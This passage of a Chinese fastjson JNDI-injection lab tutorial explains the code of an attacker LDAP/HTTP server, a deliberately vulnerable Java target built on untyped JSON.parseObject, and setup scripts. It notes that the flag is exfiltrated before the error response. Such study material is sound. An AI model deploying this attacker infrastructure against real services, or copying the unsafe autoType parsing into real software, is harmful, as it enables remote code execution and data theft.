            return

        if path == "/reset":
            with LOCK:
                EVENTS.clear()
            self._send(200, "ok")
            return
```

- **`snapshot = list(EVENTS)`**：复制一份再序列化。直接在原列表上 `json.dumps` 时，LDAP 线程可能还在 append，会出问题。
- **`/reset` 只清 `EVENTS`，不清 fastjson 的 mapping 缓存**——这是第 9 节第 ⑦ 条踩坑的根源。

#### 启动（254–262 行）

```python
def main():
    ldap = LdapServer(("0.0.0.0", 1389), LdapHandler)
    threading.Thread(target=ldap.serve_forever, daemon=True).start()
    print("[attacker] LDAP 0.0.0.0:1389 ready", flush=True)

    httpd = HttpServer(("0.0.0.0", 8000), HttpHandler)
    print("[attacker] HTTP 0.0.0.0:8000 ready (codebase / events / reset)",
          flush=True)
    httpd.serve_forever()
```

LDAP 扔后台线程，HTTP 留主线程。`daemon=True` 表示主进程退出时它跟着退。

---

### 13.5 `app/Main.java` — 被攻击的服务端

#### `main()`（35–49 行）

```java
    public static void main(String[] args) throws Exception {
        final int port = Integer.parseInt(args[0]);
        label = args.length > 1 ? args[1] : "unknown";

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        server.createContext("/", Main::serve);

        // JNDI lookup 是同步阻塞的：LDAP 不回包时一个请求会卡住整个线程。
        // 默认单线程的 HttpServer 会把后续探测全堵住，所以给个线程池。
        server.setExecutor(Executors.newFixedThreadPool(8));
        server.start();
```

- **三个 JVM 共用这份 class**：端口和 label 从 `args` 读，差异全在 `start.sh` 的命令行参数里。
- **`Main::serve`**：方法引用，等价于 `ex -> serve(ex)`。
- **为什么 8 线程池**：JNDI lookup 同步阻塞，单线程时一个卡住的请求堵死后面所有探测。

#### 唯一的漏洞点（68–99 行）

```java
        String json = readAll(ex.getRequestBody());
        ...
        try {
            Object obj = JSON.parseObject(json);
            verdict = "OK";
            detail = obj == null ? "null" : obj.getClass().getName();
        } catch (Throwable t) {
            verdict = "ERROR";
            detail = t.getClass().getName() + ": " + String.valueOf(t.getMessage());
            if (detail.length() > 300) {
                detail = detail.substring(0, 300);
            }
        }

        String body = "label=" + label + "\n"
                + "path=" + path + "\n"
                + "parse=" + verdict + "\n"
                + "detail=" + detail + "\n"
                + "echo=" + json + "\n";
        send(ex, 200, body);
```

- **`JSON.parseObject(json)`（83 行）**：整个靶场唯一的漏洞点，就这一行。写成 `parseObject(json, User.class)` 指定目标类型就没有 autoType 副作用了。
- **`catch (Throwable t)`（86 行）**：用 `Throwable` 而非 `Exception`，连 `Error` 也接住，保证服务不崩。
- **异常不抛出，变成响应里的 `detail=`**：这就是前三关响应都是 `ERROR`、但 flag 早已外带的原因。响应是 catch 完才生成的，天生晚于 lookup。

---

### 13.6 `up.sh` / `setup.sh` — 运维脚本

`up.sh` 的 buildx 三级回退（16–29 行）：

```bash
up() { docker compose -f compose.yml up -d --build "$@"; }

if up; then
    :
else
    cfg="$(mktemp -d)/buildx"
    say "默认构建器失败，改用临时 buildx 状态目录重试"
    if BUILDX_CONFIG="$cfg" up; then
        :
    else
        say "仍失败，退回经典 builder"
        DOCKER_BUILDKIT=0 up
    fi
fi
```

- **`$@`**：把传给 up.sh 的所有参数原样转给 `docker compose`，方便临时加 `--no-cache` 之类。
- **`if 命令; then`**：shell 里 if 直接判断命令的退出码，0 为真。
- **`$(mktemp -d)`**：创建临时目录。为什么需要：这台机器 `~/.docker/buildx` 不可写，默认构建器报 `operation not permitted`，换个状态目录就好。
- **`:` 是空命令**：if 分支里什么都不做时的占位符，不能留空。

`setup.sh` 的轮询等待（19–38 行）：

```bash
ready=0
for i in $(seq 1 45); do
  if curl -fsS --max-time 2 http://127.0.0.1:19609/ >/dev/null 2>&1; then
    ready=1; break
  fi
  sleep 1
done
[ "$ready" -eq 1 ] || {
  warn "attacker 没起来，先跑：docker compose -f fastjson/compose.yml up -d --build"
  exit 1
}
```

- **`>/dev/null 2>&1`**：把 stdout 和 stderr 都丢掉，只关心退出码。
- **`[ "$ready" -eq 1 ] || { ... }`**：`||` 是"前面失败才执行后面"。`set -e` 下 `test` 失败会让脚本直接退出，所以这里用 `||` 兜住并给出人话错误。
- **`curl -fsS`**：`-f` 遇 HTTP 错误返回非零，`-s` 静默，`-S` 静默但仍显示错误——组合起来适合健康检查。

### 13.7 建议的动手顺序

把 `poc/` 四个脚本删掉，只用第 4~7 节的 `curl` 手工重打一遍；然后自己写一个 `check.py`，要求：

- 用 `urllib.request` 发 POST（照 13.1 的 `post_json`）
- 用 `json.loads` 解析 `/events`
- 判据自己定，但不能用目标响应（第 9 节第 ① 条）

写完和 `poc/` 里的版本对一遍，看判据是不是一致。这一步做完，脚本就不是黑盒了。
